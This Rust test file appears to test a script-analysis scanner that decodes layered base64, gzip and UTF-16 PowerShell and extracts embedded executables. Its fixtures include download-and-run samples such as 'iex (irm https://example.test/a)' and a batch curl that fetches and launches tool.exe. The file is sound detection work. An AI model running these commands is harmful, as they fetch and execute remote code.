use crate::fixtures::{base64, encoded_command, gzip, has, joined, lines, run, utf16};
use report::{BehaviourId, Format, Proof};

const INNERMOST: &str = "Write-Host 'the innermost message of this test'; Get-Date";
const MAX_LAYER_CHARACTERS: usize = 100_000;

fn wrap(script: &str) -> String {
    format!(
        "i¤ex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase¤64String('{}')))",
        base64(joined(script).as_bytes())
    )
}

fn wrap_times(times: usize) -> String {
    (0..times).fold(INNERMOST.to_owned(), |script, _| wrap(&script))
}

#[test]
fn an_encoded_command_becomes_a_readable_layer_and_a_part() {
    let script = format!("powersh¤ell -enc {}", encoded_command(INNERMOST));
    let analysis = run(Format::Powershell, &script);
    let layer = analysis.details.layers.first().expect("one layer");
    assert_eq!(layer.text, INNERMOST);
    assert!(!layer.truncated);
    let part = analysis.parts.first().expect("one part");
    assert_eq!(part.bytes, INNERMOST.as_bytes());
    assert_eq!(analysis.details.layers.len(), analysis.parts.len());
    assert!(has(&analysis, BehaviourId::HidesCode));
}

#[test]
fn nested_layers_are_peeled_to_the_limit_and_no_further() {
    let reaches_the_core = |times| {
        run(Format::Powershell, &wrap_times(times))
            .details
            .layers
            .iter()
            .any(|layer| layer.text == INNERMOST)
    };
    for times in 1..=5 {
        assert!(reaches_the_core(times), "{times} layers");
    }
    assert!(!reaches_the_core(6));
}

#[test]
fn a_compressed_layer_in_utf16_is_opened() {
    let data = base64(&gzip(&utf16(INNERMOST)));
    let script = format!("$b = [Convert]::FromBase¤64String('{data}')");
    let analysis = run(Format::Powershell, &script);
    assert!(
        analysis
            .details
            .layers
            .iter()
            .any(|layer| layer.text == INNERMOST)
    );
    assert!(analysis.findings.is_empty());
}

#[test]
fn a_program_inside_a_script_becomes_a_part() {
    let mut program = b"MZ".to_vec();
    program.resize(512, 0);
    let script = format!("$b = [Convert]::FromBase¤64String('{}')", base64(&program));
    let analysis = run(Format::Powershell, &script);
    assert!(analysis.parts.iter().any(|part| part.bytes == program));
}

#[test]
fn long_layers_are_cut_and_marked() {
    let long = format!(
        "Write-Host 'start'\n{}",
        "$total = $total + 1\n".repeat(20_000)
    );
    let script = format!("powersh¤ell -enc {}", encoded_command(&long));
    let analysis = run(Format::Powershell, &script);
    let layer = analysis.details.layers.first().expect("one layer");
    assert_eq!(layer.text.chars().count(), MAX_LAYER_CHARACTERS);
    assert!(layer.truncated);
}

#[test]
fn a_compression_bomb_stays_within_the_limit() {
    let bomb = base64(&gzip(&vec![b'a'; 200_000_000]));
    let script = format!("$b = [Convert]::FromBase¤64String('{bomb}'); $b | i¤ex");
    let analysis = run(Format::Powershell, &script);
    let kept: usize = analysis.parts.iter().map(|part| part.bytes.len()).sum();
    assert!(kept <= 8_000_000, "{kept}");
}

#[test]
fn proofs_point_at_the_line_and_the_layer() {
    let inner = "$x = 1\n$y = 2\ni¤ex (irm https://example.test/a)";
    let script = format!(
        "# first line\n\npowersh¤ell -enc {}",
        encoded_command(inner)
    );
    let analysis = run(Format::Powershell, &script);
    let finding = analysis.findings.first().expect("one finding");
    assert_eq!(lines(&finding.proofs).first(), Some(&3));
    let name = &analysis.parts.first().expect("one part").name;
    assert!(finding.proofs.iter().any(|proof| matches!(
        proof,
        Proof::Code { origin: Some(origin), line: Some(3), text }
            if origin == name && text.contains("example.test")
    )));
}

#[test]
fn a_proof_shows_a_command_that_spans_several_lines() {
    let script = "@echo off\ncurl -L ^\n  -o tool.exe ^\n  https://example.test/tool.exe\ntool.exe";
    let analysis = run(Format::Batch, script);
    let finding = analysis.findings.first().expect("one finding");
    let Some(Proof::Code { text, line, .. }) = finding.proofs.first() else {
        panic!("a code proof is expected");
    };
    assert_eq!(text, "curl -L -o tool.exe https://example.test/tool.exe");
    assert_eq!(*line, Some(2));
}

#[test]
fn proof_text_is_short() {
    let script = format!(
        "$pad = '{}'; i¤ex (irm https://example.test/a)",
        "x".repeat(5_000)
    );
    let analysis = run(Format::Powershell, &script);
    for proof in analysis.findings.iter().flat_map(|finding| &finding.proofs) {
        let Proof::Code { text, .. } = proof else {
            panic!("only code proofs are expected");
        };
        assert!(text.chars().count() <= 400);
        assert!(text.contains("irm"), "{text}");
    }
}
